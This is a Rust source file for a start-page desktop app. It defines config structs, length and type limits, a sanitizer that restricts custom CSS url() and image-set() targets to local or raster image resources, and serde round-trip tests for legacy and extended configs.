            "自定义 CSS 包含不安全的脚本协议或表达式（如 expression/javascript:）".to_string(),
        );
    }

    // 1. Validate every standalone or nested `url(...)` call
    let norm_bytes = normalized.as_bytes();
    let mut url_cursor = 0usize;
    while url_cursor < normalized.len() {
        let Some(mat) = css_url_fn_regex().find_at(&normalized, url_cursor) else {
            break;
        };
        let start = mat.start();
        if start > 0 {
            let prev = norm_bytes[start - 1];
            if prev.is_ascii_alphanumeric() || prev == b'_' || prev == b'-' {
                url_cursor = mat.end();
                continue;
            }
        }
        let body_start = mat.end();
        let close_idx = find_matching_closing_paren(&normalized, body_start)
            .ok_or_else(|| "自定义 CSS 包含未闭合的 url() 函数".to_string())?;
        let candidate = extract_css_url_argument(&normalized[body_start..close_idx])?;
        if !is_safe_custom_css_asset_url(&candidate) {
            return Err(
                "自定义 CSS url() 仅允许引用安全的 /uploads/、idb://、blob: 或光栅 data:image/ 资源，禁止外部链接或 /api/ 请求"
                    .to_string(),
            );
        }
        url_cursor = close_idx + 1;
    }

    // 2. Validate every `image-set(...)` / `-webkit-image-set(...)` (including bare string URLs)
    let mut iset_cursor = 0usize;
    while iset_cursor < normalized.len() {
        let Some(mat) = css_image_set_fn_regex().find_at(&normalized, iset_cursor) else {
            break;
        };
        let start = mat.start();
        if start > 0 {
            let prev = norm_bytes[start - 1];
            if prev.is_ascii_alphanumeric() || prev == b'_' {
                iset_cursor = mat.end();
                continue;
            }
        }
        let body_start = mat.end();
        let close_idx = find_matching_closing_paren(&normalized, body_start)
            .ok_or_else(|| "自定义 CSS 包含未闭合的 image-set() 函数".to_string())?;
        validate_image_set_body(&normalized[body_start..close_idx])?;
        iset_cursor = close_idx + 1;
    }

    Ok(())
}

fn validate_image_set_body(body: &str) -> Result<(), String> {
    if body.trim().is_empty() {
        return Err("自定义 CSS image-set() 内容不能为空".to_string());
    }

    let bytes = body.as_bytes();
    let len = bytes.len();
    let mut i = 0usize;
    let mut has_valid_image = false;

    while i < len {
        let rest = &body[i..];

        // 1. Skip safe `type("image/webp")` MIME descriptors
        if (i == 0
            || !(bytes[i - 1].is_ascii_alphanumeric()
                || bytes[i - 1] == b'_'
                || bytes[i - 1] == b'-'))
            && rest.len() >= 5
            && rest[..4].eq_ignore_ascii_case("type")
        {
            if let Some(caps) = css_type_fn_prefix_regex().captures(rest) {
                let mime = caps.get(1).map(|m| m.as_str().trim()).unwrap_or("");
                if !css_valid_image_mime_regex().is_match(mime) {
                    return Err("自定义 CSS image-set() 包含非法的 type() 媒体类型".to_string());
                }
                i += caps.get(0).unwrap().end();
                continue;
            }
        }

        // 2. Explicit `url(...)` inside `image-set(...)` (already validated above, just skip past `)`)
        if (i == 0
            || !(bytes[i - 1].is_ascii_alphanumeric()
                || bytes[i - 1] == b'_'
                || bytes[i - 1] == b'-'))
            && rest.len() >= 4
            && rest[..3].eq_ignore_ascii_case("url")
        {
            if let Some(mat) = css_url_fn_regex().find(rest) {
                if mat.start() == 0 {
                    let arg_start = i + mat.end();
                    let arg_close = find_matching_closing_paren(body, arg_start)
                        .ok_or_else(|| "自定义 CSS image-set() 内 url() 未闭合".to_string())?;
                    let candidate = extract_css_url_argument(&body[arg_start..arg_close])?;
                    if !is_safe_custom_css_asset_url(&candidate) {
                        return Err(
                            "自定义 CSS image-set() 仅允许引用安全的本地或光栅图片资源".to_string()
                        );
                    }
                    has_valid_image = true;
                    i = arg_close + 1;
                    continue;
                }
            }
        }

        // 3. Bare string URL `"..."` inside `image-set("..." 1x)`
        if bytes[i] == b'"' {
            let mut end = i + 1;
            let mut closed = false;
            while end < len {
                if bytes[end] == b'\\' {
                    end += 2;
                    continue;
                }
                if bytes[end] == b'"' {
                    closed = true;
                    break;
                }
                end += 1;
            }
            if !closed {
                return Err("自定义 CSS image-set() 内字符串未闭合".to_string());
            }
            let candidate = unescape_normalized_css_quoted(&body[i + 1..end]);
            if !is_safe_custom_css_asset_url(&candidate) {
                return Err(
                    "自定义 CSS image-set() 仅允许引用安全的 /uploads/、idb://、blob: 或光栅 data:image/ 资源"
                        .to_string(),
                );
            }
            has_valid_image = true;
            i = end + 1;
            continue;
        }

        let ch_len = body[i..].chars().next().map(char::len_utf8).unwrap_or(1);
        i += ch_len;
    }

    if !has_valid_image {
        return Err("自定义 CSS image-set() 未包含有效的安全图片地址".to_string());
    }
    Ok(())
}

fn validate_desktop_item_tree(
    item: &DesktopItem,
    depth: usize,
    total_items: &mut usize,
) -> Result<(), String> {
    *total_items = total_items.saturating_add(1);
    if *total_items > MAX_TOTAL_DESKTOP_ITEMS {
        return Err(format!(
            "桌面图标与组件总数量不能超过 {} 个",
            MAX_TOTAL_DESKTOP_ITEMS
        ));
    }
    if depth > MAX_FOLDER_NESTING_DEPTH {
        return Err("桌面文件夹嵌套层级过深".to_string());
    }
    if item.id.trim().is_empty() || item.id.chars().count() > 128 {
        return Err("桌面项目 ID 长度必须在 1~128 个字符之间".to_string());
    }
    if item.name.chars().count() > 256 {
        return Err("桌面项目名称长度不能超过 256 个字符".to_string());
    }
    if !matches!(
        item.item_type.as_str(),
        "link" | "folder" | "widget" | "system" | "tool"
    ) {
        return Err(format!(
            "不支持的桌面项目类型: {}",
            item.item_type.chars().take(32).collect::<String>()
        ));
    }
    if !matches!(item.size.as_str(), "1x1" | "2x1" | "1x2" | "2x2" | "4x2") {
        return Err(format!(
            "不支持的桌面项目尺寸: {}",
            item.size.chars().take(16).collect::<String>()
        ));
    }
    if let Some(ref wt) = item.widget_type {
        let wt_trimmed = wt.trim();
        if !wt_trimmed.is_empty()
            && !matches!(
                wt_trimmed,
                "weather"
                    | "todo"
                    | "notes"
                    | "pomodoro"
                    | "translate"
                    | "ai"
                    | "clock"
                    | "countdown"
                    | "hotlist"
                    | "quotes"
            )
        {
            return Err(format!(
                "不支持的小组件类型: {}",
                wt_trimmed.chars().take(32).collect::<String>()
            ));
        }
    }
    if let Some(ref icon_text) = item.icon_text {
        if icon_text.chars().count() > 32 {
            return Err("桌面图标文字长度不能超过 32 个字符".to_string());
        }
    }
    if let Some(ref desc) = item.description {
        if desc.chars().count() > 1024 {
            return Err("桌面项目描述长度不能超过 1024 个字符".to_string());
        }
    }
    if let Some(ref url) = item.url {
        validate_safe_link_or_font_url(url, "桌面图标链接")?;
    }
    if let Some(ref icon) = item.icon {
        validate_safe_icon_value(icon, "桌面图标资源")?;
    }
    if let Some(ref bg_color) = item.bg_color {
        validate_optional_css_color(bg_color, "桌面图标背景色")?;
    }
    if let Some(ref cfg_val) = item.config {
        validate_json_value_depth(cfg_val, MAX_JSON_VALUE_DEPTH, "桌面组件 config")?;
    }
    if let Some(ref shell_val) = item.shell {
        validate_json_value_depth(shell_val, MAX_JSON_VALUE_DEPTH, "桌面组件 shell")?;
        if let Some(shell_obj) = shell_val.as_object() {
            if let Some(op) = shell_obj.get("opacity").and_then(|v| v.as_f64()) {
                validate_unit_ratio(op, "桌面组件 shell.opacity")?;
            }
            if let Some(tint) = shell_obj.get("bgTint").and_then(|v| v.as_str()) {
                validate_optional_css_color(tint, "桌面组件 shell.bgTint")?;
            }
        }
    }
    if let Some(ref children) = item.children {
        if children.len() > MAX_ITEMS_PER_CONTAINER {
            return Err(format!(
                "单个文件夹内项目数量不能超过 {} 个",
                MAX_ITEMS_PER_CONTAINER
            ));
        }
        for child in children {
            validate_desktop_item_tree(child, depth + 1, total_items)?;
        }
    }
    Ok(())
}

#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct LayoutSettings {
    pub mode: String,
    pub theme: String,
    pub scroll_switch_page: bool,
    pub show_page_indicator: bool,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub show_advanced_settings: Option<bool>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub potato_mode: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub custom_font_family: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub custom_font_url: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub custom_css: Option<String>,
}

impl Default for LayoutSettings {
    fn default() -> Self {
        Self {
            mode: "widget".to_string(),
            theme: "auto".to_string(),
            scroll_switch_page: true,
            show_page_indicator: true,
            show_advanced_settings: None,
            potato_mode: None,
            custom_font_family: None,
            custom_font_url: None,
            custom_css: None,
        }
    }
}

#[derive(Debug, Clone, Default, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct UserSettings {
    #[serde(default)]
    pub open_mode: OpenModeSettings,
    #[serde(default)]
    pub search_bar: SearchBarSettings,
    #[serde(default)]
    pub dock: DockSettings,
    #[serde(default)]
    pub icon: IconSettings,
    #[serde(default)]
    pub clock: ClockSettings,
    #[serde(default)]
    pub wallpaper: WallpaperSettings,
    #[serde(default)]
    pub layout: LayoutSettings,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct TodoItem {
    pub id: String,
    pub text: String,
    pub done: bool,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub priority: Option<String>,
    pub created_at: String,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct NoteItem {
    pub id: String,
    pub title: String,
    pub content: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub color: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub theme: Option<String>,
    pub updated_at: String,
}

fn deserialize_optional_daily_history<'de, D>(
    deserializer: D,
) -> Result<Option<std::collections::HashMap<String, u32>>, D::Error>
where
    D: Deserializer<'de>,
{
    #[derive(Deserialize)]
    #[serde(transparent)]
    struct LenientU32(#[serde(deserialize_with = "deserialize_lenient_u32")] u32);

    let raw = Option::<std::collections::HashMap<String, LenientU32>>::deserialize(deserializer)?;
    Ok(raw.map(|map| map.into_iter().map(|(k, v)| (k, v.0)).collect()))
}

#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct PomodoroState {
    #[serde(deserialize_with = "deserialize_lenient_u32")]
    pub focus_minutes: u32,
    #[serde(deserialize_with = "deserialize_lenient_u32")]
    pub short_break_minutes: u32,
    #[serde(deserialize_with = "deserialize_lenient_u32")]
    pub long_break_minutes: u32,
    #[serde(deserialize_with = "deserialize_lenient_u32")]
    pub completed_count: u32,
    #[serde(
        default,
        skip_serializing_if = "Option::is_none",
        deserialize_with = "deserialize_optional_daily_history"
    )]
    pub daily_history: Option<std::collections::HashMap<String, u32>>,
}

impl Default for PomodoroState {
    fn default() -> Self {
        Self {
            focus_minutes: 25,
            short_break_minutes: 5,
            long_break_minutes: 15,
            completed_count: 0,
            daily_history: None,
        }
    }
}

#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct WeatherCoords {
    pub lat: f64,
    pub lon: f64,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct WidgetData {
    #[serde(default)]
    pub todos: Vec<TodoItem>,
    #[serde(default)]
    pub notes: Vec<NoteItem>,
    #[serde(default = "default_weather_city")]
    pub weather_city: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub weather_coords: Option<WeatherCoords>,
    #[serde(default)]
    pub pomodoro: PomodoroState,
}

fn default_weather_city() -> String {
    "北京".to_string()
}

impl Default for WidgetData {
    fn default() -> Self {
        Self {
            todos: Vec::new(),
            notes: Vec::new(),
            weather_city: default_weather_city(),
            weather_coords: None,
            pomodoro: PomodoroState::default(),
        }
    }
}

#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct DesktopConfig {
    #[serde(default)]
    pub pages: Vec<DesktopPage>,
    #[serde(default)]
    pub dock: Vec<DockItem>,
    #[serde(default)]
    pub search_engines: Vec<SearchEngine>,
    #[serde(default = "default_active_engine_id")]
    pub active_engine_id: String,
    #[serde(default)]
    pub search_history: Vec<String>,
    #[serde(default)]
    pub settings: UserSettings,
    #[serde(default)]
    pub favorite_wallpapers: Vec<String>,
    #[serde(default)]
    pub widget_data: WidgetData,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub extra: Option<serde_json::Value>,
}

impl DesktopConfig {
    /// Validate incoming user config fields while remaining 100% forward/backward compatible.
    pub fn validate(&self) -> Result<(), String> {
        if self.pages.len() > MAX_DESKTOP_PAGES {
            return Err(format!("桌面分页数量不能超过 {} 页", MAX_DESKTOP_PAGES));
        }
        if self.dock.len() > MAX_DOCK_ITEMS {
            return Err(format!("Dock 栏项目数量不能超过 {} 个", MAX_DOCK_ITEMS));
        }
        if self.search_engines.len() > MAX_SEARCH_ENGINES {
            return Err(format!(
                "搜索引擎列表数量不能超过 {} 个",
                MAX_SEARCH_ENGINES
            ));
        }
        if self.search_history.len() > MAX_SEARCH_HISTORY_ITEMS {
            return Err(format!(
                "搜索历史记录条数不能超过 {} 条",
                MAX_SEARCH_HISTORY_ITEMS
            ));
        }
        if self.favorite_wallpapers.len() > MAX_FAVORITE_WALLPAPERS {
            return Err(format!(
                "收藏壁纸数量不能超过 {} 张",
                MAX_FAVORITE_WALLPAPERS
            ));
        }
        if self.widget_data.todos.len() > MAX_TODOS {
            return Err(format!("待办事项数量不能超过 {} 条", MAX_TODOS));
        }
        if self.widget_data.notes.len() > MAX_NOTES {
            return Err(format!("便签数量不能超过 {} 条", MAX_NOTES));
        }
        if let Some(ref history) = self.widget_data.pomodoro.daily_history {
            if history.len() > MAX_POMODORO_HISTORY_DAYS {
                return Err(format!(
                    "番茄钟历史统计记录不能超过 {} 条",
                    MAX_POMODORO_HISTORY_DAYS
                ));
            }
        }
        if let Some(ref extra) = self.extra {
            validate_json_value_depth(extra, MAX_JSON_VALUE_DEPTH, "扩展字段 extra")?;
        }

        let layout_mode = self.settings.layout.mode.trim();
        if !layout_mode.is_empty() && !matches!(layout_mode, "widget" | "minimal") {
            return Err("布局模式仅支持 widget 或 minimal".to_string());
        }

        let theme = self.settings.layout.theme.trim();
        if !theme.is_empty() && !matches!(theme, "light" | "dark" | "auto" | "sunset") {
            return Err("主题模式仅支持 light、dark、auto 或 sunset".to_string());
        }

        validate_unit_ratio(self.settings.search_bar.opacity, "搜索栏透明度")?;
        validate_unit_ratio(self.settings.dock.opacity, "Dock 栏透明度")?;
        validate_unit_ratio(self.settings.icon.opacity, "图标透明度")?;
        validate_unit_ratio(self.settings.wallpaper.mask_opacity, "壁纸遮罩浓度")?;

        validate_optional_css_color(&self.settings.icon.name_color, "图标文字颜色")?;
        validate_optional_css_color(&self.settings.clock.color, "时钟文字颜色")?;

        if let Some(ref coords) = self.widget_data.weather_coords {
            if !coords.lat.is_finite()
                || !coords.lon.is_finite()
                || !(-90.0..=90.0).contains(&coords.lat)
                || !(-180.0..=180.0).contains(&coords.lon)
            {
                return Err("天气组件经纬度坐标超出有效范围".to_string());
            }
        }

        if let Some(ref css) = self.settings.layout.custom_css {
            validate_safe_custom_css(css)?;
        }

        if let Some(ref font_family) = self.settings.layout.custom_font_family {
            if font_family.chars().count() > 256 {
                return Err("自定义字体名称长度不能超过 256 个字符".to_string());
            }
        }

        if let Some(ref font_url) = self.settings.layout.custom_font_url {
            if font_url.len() > 2048 {
                return Err("自定义字体链接长度不能超过 2048 个字符".to_string());
            }
            validate_safe_link_or_font_url(font_url, "自定义字体链接")?;
        }

        if !self.settings.wallpaper.value.trim().is_empty() {
            validate_safe_wallpaper_value(&self.settings.wallpaper.value, None, "桌面壁纸地址")?;
        }
        if let Some(ref thumb) = self.settings.wallpaper.thumbnail {
            if !thumb.trim().is_empty() {
                validate_safe_wallpaper_value(thumb, None, "桌面壁纸缩略图")?;
            }
        }

        for fav in &self.favorite_wallpapers {
            if !fav.trim().is_empty() {
                validate_safe_wallpaper_value(fav, None, "收藏壁纸地址")?;
            }
        }

        let mut total_items = 0usize;
        for page in &self.pages {
            if page.id.trim().is_empty() || page.id.chars().count() > 128 {
                return Err("桌面分页 ID 长度必须在 1~128 个字符之间".to_string());
            }
            if page.name.chars().count() > 128 {
                return Err("桌面分页名称长度不能超过 128 个字符".to_string());
            }
            if page.items.len() > MAX_ITEMS_PER_CONTAINER {
                return Err(format!(
                    "单页桌面项目数量不能超过 {} 个",
                    MAX_ITEMS_PER_CONTAINER
                ));
            }
            for item in &page.items {
                validate_desktop_item_tree(item, 0, &mut total_items)?;
            }
        }

        for dock_item in &self.dock {
            if dock_item.id.trim().is_empty() || dock_item.id.chars().count() > 128 {
                return Err("Dock 项目 ID 长度必须在 1~128 个字符之间".to_string());
            }
            if dock_item.name.chars().count() > 256 {
                return Err("Dock 项目名称长度不能超过 256 个字符".to_string());
            }
            if !matches!(dock_item.item_type.as_str(), "link" | "system" | "tool") {
                return Err(format!(
                    "不支持的 Dock 项目类型: {}",
                    dock_item.item_type.chars().take(32).collect::<String>()
                ));
            }
            if let Some(ref icon_text) = dock_item.icon_text {
                if icon_text.chars().count() > 32 {
                    return Err("Dock 图标文字长度不能超过 32 个字符".to_string());
                }
            }
            if let Some(ref url) = dock_item.url {
                validate_safe_link_or_font_url(url, "Dock 图标链接")?;
            }
            if let Some(ref icon) = dock_item.icon {
                validate_safe_icon_value(icon, "Dock 图标资源")?;
            }
            if let Some(ref bg_color) = dock_item.bg_color {
                validate_optional_css_color(bg_color, "Dock 图标背景色")?;
            }
        }

        for todo in &self.widget_data.todos {
            if todo.text.chars().count() > 2000 {
                return Err("单条待办内容长度不能超过 2000 个字符".to_string());
            }
        }

        for note in &self.widget_data.notes {
            if note.title.chars().count() > 256 {
                return Err("便签标题长度不能超过 256 个字符".to_string());
            }
            if note.content.chars().count() > 50_000 {
                return Err("单条便签内容长度不能超过 50000 个字符".to_string());
            }
            if let Some(ref color) = note.color {
                validate_optional_css_color(color, "便签背景色")?;
            }
        }

        for query in &self.search_history {
            if query.chars().count() > 512 {
                return Err("单条搜索历史长度不能超过 512 个字符".to_string());
            }
        }

        for engine in &self.search_engines {
            if engine.id.trim().is_empty() || engine.id.chars().count() > 64 {
                return Err("搜索引擎 ID 长度必须在 1~64 个字符之间".to_string());
            }
            if engine.name.chars().count() > 128 {
                return Err("搜索引擎名称长度不能超过 128 个字符".to_string());
            }
            if !engine.url.trim().is_empty() {
                validate_safe_link_or_font_url(&engine.url, "搜索引擎链接")?;
            }
            if let Some(ref icon) = engine.icon {
                validate_safe_icon_value(icon, "搜索引擎图标")?;
            }
        }

        if let Some(ref potato) = self.settings.layout.potato_mode {
            let p = potato.trim();
            if !p.is_empty() && !matches!(p, "auto" | "on" | "off") {
                return Err("低配性能模式仅支持 auto、on 或 off".to_string());
            }
        }

        if let Some(ref greeting_name) = self.settings.clock.greeting_name {
            if greeting_name.chars().count() > 64 {
                return Err("问候语昵称长度不能超过 64 个字符".to_string());
            }
        }

        Ok(())
    }
}

pub(crate) fn default_active_engine_id() -> String {
    "baidu".to_string()
}

// ============================================================================
// 4. Config Sync, Cloud Backup & Upload DTOs
// ============================================================================

#[derive(Debug, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct UserConfigResponse {
    pub config: DesktopConfig,
    pub version: i64,
    pub is_default: bool,
    pub updated_at: String,
}

#[derive(Debug, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct SaveConfigRequest {
    pub config: DesktopConfig,
    #[serde(default)]
    pub expected_version: Option<i64>,
}

#[derive(Debug, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct SaveConfigResponse {
    pub version: i64,
    pub updated_at: String,
}

#[derive(Debug, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct ResetConfigResponse {
    pub config: DesktopConfig,
    pub version: i64,
    pub updated_at: String,
}

#[derive(Debug, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct BackupListResponse {
    pub items: Vec<BackupRecord>,
}

#[derive(Debug, Default, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct CreateBackupRequest {
    #[serde(default)]
    pub note: Option<String>,
    #[serde(default)]
    pub source: Option<String>,
    #[serde(default)]
    pub config: Option<DesktopConfig>,
}

#[derive(Debug, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct LatestBackupTimeResponse {
    pub latest_backup_at: Option<String>,
    pub total_backups: i64,
}

#[derive(Debug, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct DeleteIdResponse {
    pub deleted: bool,
    pub id: String,
}

#[derive(Debug, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct UploadResponse {
    pub id: String,
    pub url: String,
    pub filename: String,
    pub original_name: String,
    pub mime_type: String,
    pub size_bytes: i64,
    pub purpose: String,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct UploadListItem {
    pub id: String,
    pub url: String,
    pub filename: String,
    pub original_name: String,
    pub mime_type: String,
    pub size_bytes: i64,
    pub purpose: String,
    pub created_at: String,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct UploadListResponse {
    pub items: Vec<UploadListItem>,
    pub used_bytes: i64,
    pub quota_bytes: i64,
}

// ============================================================================
// 5. Directory, Wallpaper & AI DTOs
// ============================================================================

#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct DirectoryCategory {
    pub id: String,
    pub name: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub icon: Option<String>,
    #[serde(default)]
    pub sort_order: i64,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct RoleCategory {
    pub id: String,
    pub name: String,
    #[serde(default)]
    pub sort_order: i64,
}

#[derive(Debug, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct DirectoryCategoriesResponse {
    pub categories: Vec<DirectoryCategory>,
    pub roles: Vec<RoleCategory>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct DirectoryLink {
    pub id: String,
    pub name: String,
    pub url: String,
    #[serde(default)]
    pub description: String,
    pub category_id: String,
    #[serde(default)]
    pub role_tag: Option<String>,
    #[serde(default)]
    pub icon: Option<String>,
    #[serde(default)]
    pub bg_color: Option<String>,
    #[serde(default)]
    pub icon_text: Option<String>,
}

impl From<DirectoryLinkRow> for DirectoryLink {
    fn from(r: DirectoryLinkRow) -> Self {
        Self {
            id: r.id,
            name: r.name,
            url: r.url,
            description: r.description,
            category_id: r.category_id,
            role_tag: r.role_tag,
            icon: r.icon,
            bg_color: r.bg_color,
            icon_text: r.icon_text,
        }
    }
}

#[derive(Debug, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct DirectoryLinksResponse {
    pub items: Vec<DirectoryLink>,
    pub total: i64,
    pub page: i64,
    pub limit: i64,
}

#[derive(Debug, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct DirectoryPresetsResponse {
    pub default_desktop_pages: Vec<DesktopPage>,
    pub default_dock: Vec<DockItem>,
    pub search_engines: Vec<SearchEngine>,
    pub default_settings: UserSettings,
    pub default_widget_data: WidgetData,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct WallpaperItem {
    pub id: String,
    pub category: String,
    #[serde(rename = "type")]
    pub wallpaper_type: String,
    pub title: String,
    pub url: String,
    #[serde(default)]
    pub thumbnail: Option<String>,
    #[serde(default)]
    pub fallback_color: Option<String>,
    #[serde(default)]
    pub copyright: Option<String>,
}

impl From<WallpaperRow> for WallpaperItem {
    fn from(r: WallpaperRow) -> Self {
        Self {
            id: r.id,
            category: r.category,
            wallpaper_type: r.wallpaper_type,
            title: r.title,
            url: r.url,
            thumbnail: r.thumbnail,
            fallback_color: r.fallback_color,
            copyright: r.copyright,
        }
    }
}

#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct WallpaperFavorite {
    pub id: String,
    pub wallpaper_id: Option<String>,
    #[serde(rename = "type")]
    pub wallpaper_type: String,
    pub url: String,
    pub thumbnail: Option<String>,
    pub title: String,
    pub created_at: String,
}

impl From<WallpaperFavoriteRow> for WallpaperFavorite {
    fn from(r: WallpaperFavoriteRow) -> Self {
        Self {
            id: r.id,
            wallpaper_id: r.wallpaper_id,
            wallpaper_type: r.wallpaper_type,
            url: r.url,
            thumbnail: r.thumbnail,
            title: r.title,
            created_at: r.created_at,
        }
    }
}

#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct AiCloudSettings {
    pub sync_enabled: bool,
    pub base_url: String,
    pub model: String,
    pub has_cloud_key: bool,
    pub masked_api_key: Option<String>,
    pub updated_at: Option<String>,
}

#[derive(Debug, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct UpdateAiSettingsRequest {
    pub sync_enabled: bool,
    pub base_url: String,
    pub model: String,
    #[serde(default)]
    pub api_key: Option<String>,
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::{json, Value};

    #[test]
    fn legacy_desktop_config_deserializes_cleanly_without_new_optional_fields() {
        let legacy_json = json!({
            "pages": [{
                "id": "page-1",
                "name": "主页",
                "items": [{
                    "id": "w-weather",
                    "type": "widget",
                    "name": "天气",
                    "size": "2x2",
                    "widgetType": "weather"
                }]
            }],
            "dock": [],
            "searchEngines": [],
            "activeEngineId": "baidu",
            "searchHistory": ["rust"],
            "settings": {
                "openMode": { "iconOpenInNewTab": true, "searchOpenInNewTab": true },
                "searchBar": {
                    "visible": true, "height": 46, "borderRadius": 23, "opacity": 0.85,
                    "showHistory": true, "showSuggestions": true, "enableTranslate": true,
                    "autoClearInput": false, "placeholder": "搜索..."
                },
                "dock": {
                    "visible": true, "autoHide": false, "iconSize": 48, "opacity": 0.72,
                    "showDivider": true, "showLabels": true
                },
                "icon": {
                    "size": 64, "borderRadius": 16, "opacity": 1.0, "gapX": 24, "gapY": 22,
                    "showName": true, "nameFontSize": 12, "nameColor": "#ffffff", "maxWidth": 1200
                },
                "clock": {
                    "visible": true, "format24h": true, "showSeconds": false, "showDate": true,
                    "showWeekday": true, "showLunar": true, "fontSize": 56, "fontWeight": 500,
                    "color": "#ffffff"
                },
                "wallpaper": {
                    "type": "solid", "value": "#1e293b", "blur": 0, "maskOpacity": 0.15,
                    "autoRotateBing": false
                },
                "layout": {
                    "mode": "widget", "theme": "auto", "scrollSwitchPage": true, "showPageIndicator": true
                }
            },
            "favoriteWallpapers": [],
            "widgetData": {
                "todos": [],
                "notes": [{
                    "id": "n1", "title": "旧便签", "content": "内容", "updatedAt": "2026-12-01T00:00:00Z"
                }],
                "weatherCity": "北京",
                "pomodoro": {
                    "focusMinutes": 25, "shortBreakMinutes": 5, "longBreakMinutes": 15, "completedCount": 3
                }
            }
        });

        let parsed: DesktopConfig =
            serde_json::from_value(legacy_json).expect("legacy DesktopConfig must deserialize");
        assert!(parsed.validate().is_ok());
        assert!(parsed.extra.is_none());
        assert!(parsed.pages[0].pinned.is_none());
        assert!(parsed.pages[0].items[0].config.is_none());
        assert!(parsed.pages[0].items[0].shell.is_none());
        assert!(parsed.widget_data.notes[0].theme.is_none());
        assert!(parsed.widget_data.pomodoro.daily_history.is_none());

        // Re-serializing legacy config omits None optional fields cleanly
        let reserialized: Value = serde_json::to_value(&parsed).unwrap();
        assert!(reserialized.get("extra").is_none());
        assert!(reserialized["pages"][0].get("pinned").is_none());
        assert!(reserialized["pages"][0]["items"][0].get("config").is_none());
    }

    #[test]
    fn extended_desktop_config_roundtrips_sunset_theme_new_widgets_and_validates_css_limit() {
        let extended_json = json!({
            "pages": [{
                "id": "page-pinned",
                "name": "置顶工作台",
                "pinned": true,
                "items": [
                    {
                        "id": "w-countdown",
                        "type": "widget",
                        "name": "发版倒数日",
                        "size": "2x1",
                        "widgetType": "countdown",
                        "config": { "targetDate": "2026-12-31", "lunar": false },
                        "shell": { "opacity": 0.9, "borderRadius": 20, "glass": true, "frameless": false }
                    },
                    {
                        "id": "w-hot",
                        "type": "widget",
                        "name": "全网热榜",
                        "size": "2x2",
                        "widgetType": "hotlist",
                        "config": { "sources": ["github", "hackernews", "v2ex"] }
                    },
                    {
                        "id": "w-quotes",
                        "type": "widget",
                        "name": "每日一言",
                        "size": "2x1",
                        "widgetType": "quotes",
                        "shell": { "frameless": true }
                    }
                ]
            }],
            "settings": {
                "searchBar": {
                    "visible": true, "height": 46, "borderRadius": 23, "opacity": 0.85,
                    "showHistory": true, "showSuggestions": true, "enableTranslate": true,
                    "autoClearInput": false, "placeholder": "搜索...",
                    "preferredTranslateEngine": "deepl",
                    "localSearchFirst": true
                },
                "clock": {
                    "visible": true, "format24h": true, "showSeconds": false, "showDate": true,
                    "showWeekday": true, "showLunar": true, "fontSize": 56, "fontWeight": 500,
                    "color": "#ffffff",
                    "showGreeting": true,
                    "greetingName": "Wood",
                    "showNaturalWeather": true
                },
                "layout": {
                    "mode": "widget",
                    "theme": "sunset",
                    "scrollSwitchPage": true,
                    "showPageIndicator": true,
                    "showAdvancedSettings": true,
                    "potatoMode": "auto",
                    "customFontFamily": "LXGW WenKai",
                    "customFontUrl": "https://cdn.example.com/lxgw.woff2",
                    "customCss": ".clock-title { letter-spacing: 0.04em; }"
                }
            },
            "widgetData": {
                "notes": [{
                    "id": "n1", "title": "灵感", "content": "架构解耦", "theme": "emerald",
                    "updatedAt": "2026-12-08T00:00:00Z"
                }],
                "pomodoro": {
                    "focusMinutes": 25, "shortBreakMinutes": 5, "longBreakMinutes": 15,
                    "completedCount": 8,
                    "dailyHistory": { "2026-12-07": 3, "2026-12-08": 5.0 }
                }
            },
            "extra": { "schemaRev": 2, "customPluginState": { "enabled": true } }
        });

        let mut cfg: DesktopConfig =
            serde_json::from_value(extended_json).expect("extended DesktopConfig must deserialize");
        assert!(cfg.validate().is_ok());

